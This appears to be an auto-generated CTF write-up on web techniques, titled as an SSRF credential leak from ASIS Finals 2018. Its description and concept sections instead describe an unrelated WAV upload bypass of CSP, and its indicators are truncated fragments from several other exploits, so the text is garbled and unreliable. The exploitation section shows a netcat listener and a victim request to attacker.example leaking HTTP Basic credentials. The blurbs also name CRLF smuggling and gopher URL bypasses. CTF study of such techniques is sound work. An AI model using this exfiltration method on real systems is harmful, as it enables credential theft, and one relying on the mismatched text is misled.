# CTF Web - Advanced Server-Side Techniques (Part 3) - SSRF Credential Leak via Attacker-Specified Outbound URL (ASIS Finals 2018)

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-0B9428BCB6BFAC49`
> Repository: ljagiello/ctf-skills
> Original path: ctf-web/server-side-advanced-3.md
> Source: https://github.com/ljagiello/ctf-skills/blob/b616f89fcc3ffe8a40fbb086429a3db2a3df0b32/ctf-web/server-side-advanced-3.md#wav-polyglot-upload-bypass-via-wave-extension-plaidctf-2018
> License: MIT
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `xss`
**Platform:** CTF Skills
**Difficulty:** 

## Description

(idIoT: Action): Site accepts ogg/wav/wave/webm/mp3 uploads and validates by parsing the RIFF/WAVE header. CSP is script-src 'self', so inline XSS fails, but a same-origin to an uploaded file would run. Browsers refuse to load responses whose Content-Type starts with audio/, yet Apache on many distros has no MIME mapping for the .wave extension and serves it as the default (usually application/octet-stream or with no Content-Type).

## Concept

(idIoT: Action): Site accepts ogg/wav/wave/webm/mp3 uploads and validates by parsing the RIFF/WAVE header. CSP is script-src 'self', so inline XSS fails, but a same-origin to an uploaded file would run. Browsers refuse to load responses whose Content-Type starts with audio/, yet Apache on many distros has no MIME mapping for the .wave extension and serves it as the default (usually application/octet-stream or with no Content-Type).

## Objective

Apply the documented SSRF Credential Leak via Attacker-Specified Outbound URL (ASIS Finals 2018) technique when a challenge shows the same pattern.

## Validation Notes

Extracted from a public technique handbook; not independently reproduced or executed in a challenge environment.

## Indicators

- (idIoT: Action): Site accepts ogg/wav/wave/webm/mp3 uploads and validates by parsing the RIFF/WAVE header. CSP is script-src 'self', so inline XSS fails, but a same-origin to an up
- WAV Polyglot Upload Bypass via .wave Extension (PlaidCTF 2018)
- Server code rejects URLs whose parsed path starts with /flaginfo, but most HTTP stacks resolve consecutive slashes equivalently. Adding one extra slash shifts the parsed path to //
- Multi-Slash URL Parser path.startswith Bypass (CSAW 2018 Finals)
- Xalan's math:random() extension uses C srand(time(NULL)). The challenge leaks 5 consecutive random values; brute-force 3 consecutive seeds (t-1, t, t+1) with libc rand() to find th
- Xalan XSLT math:random() Seed Guess (35C3 2018)
- PHP's SoapClient lets user code set the _user_agent property. That string is interpolated into the HTTP request without CRLF filtering, so injecting \r\n\r\n followed by a full HTT
- SoapClient user agent CRLF Method Smuggling (35C3 2018)
- An allowlist validator only enforces the scheme check when the URL has a host (parsed.scheme in ('http','https') if parsed.host). gopher:///host:port/data leaves the host empty in
- gopher:// No-Host URL Scheme Bypass (35C3 2018)
- Server fetches resources from a user-controlled URL and attaches its own HTTP Basic credentials to the request. Point the URL at an attacker-controlled host; the inbound request ar
- SSRF Credential Leak via Attacker-Specified Outbound URL (ASIS Finals 2018)

## Tools

file, netcat, python

## Phases

### analysis: Recognize SSRF Credential Leak via Attacker-Specified Outbound URL (ASIS Finals 2018)

Server fetches resources from a user-controlled URL and attaches its own HTTP Basic credentials to the request. Point the URL at an attacker-controlled host; the inbound request arrives with Authorization: Basic .

### exploitation: SSRF Credential Leak via Attacker-Specified Outbound URL (ASIS Finals 2018)

Apply the documented ssrf credential leak via attacker-specified outbound url (asis finals 2018) technique with challenge-specific parameters and inspect the result.

Documented artifact:
# Listener (attacker side)
nc -lvnp 80

# Victim sends:
GET / HTTP/1.1
Host: attacker.example
Authorization: Basic YmlnYnJvdGhlcjo0UWozcmM0WmhOUUt2N1J6

## Source

- Repository: `ljagiello/ctf-skills`
- Path: `ctf-web/server-side-advanced-3.md`
- Commit: `b616f89fcc3ffe8a40fbb086429a3db2a3df0b32`
- URL: https://github.com/ljagiello/ctf-skills/blob/b616f89fcc3ffe8a40fbb086429a3db2a3df0b32/ctf-web/server-side-advanced-3.md#wav-polyglot-upload-bypass-via-wave-extension-plaidctf-2018
- Source: https://github.com/ljagiello/ctf-skills/blob/b616f89fcc3ffe8a40fbb086429a3db2a3df0b32/ctf-web/server-side-advanced-3.md
- Source: https://github.com/ljagiello/ctf-skills/blob/b616f89fcc3ffe8a40fbb086429a3db2a3df0b32/ctf-web/server-side-advanced-3.md#multi-slash-url-parser-pathstartswith-bypass-csaw-2018-finals
- Source: https://github.com/ljagiello/ctf-skills/blob/b616f89fcc3ffe8a40fbb086429a3db2a3df0b32/ctf-web/server-side-advanced-3.md#xalan-xslt-mathrandom-seed-guess-35c3-2018
- Source: https://github.com/ljagiello/ctf-skills/blob/b616f89fcc3ffe8a40fbb086429a3db2a3df0b32/ctf-web/server-side-advanced-3.md#soapclient-user-agent-crlf-method-smuggling-35c3-2018
- Source: https://github.com/ljagiello/ctf-skills/blob/b616f89fcc3ffe8a40fbb086429a3db2a3df0b32/ctf-web/server-side-advanced-3.md#gopher-no-host-url-scheme-bypass-35c3-2018
- Source: https://github.com/ljagiello/ctf-skills/blob/b616f89fcc3ffe8a40fbb086429a3db2a3df0b32/ctf-web/server-side-advanced-3.md#ssrf-credential-leak-via-attacker-specified-outbound-url-asis-finals-2018

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
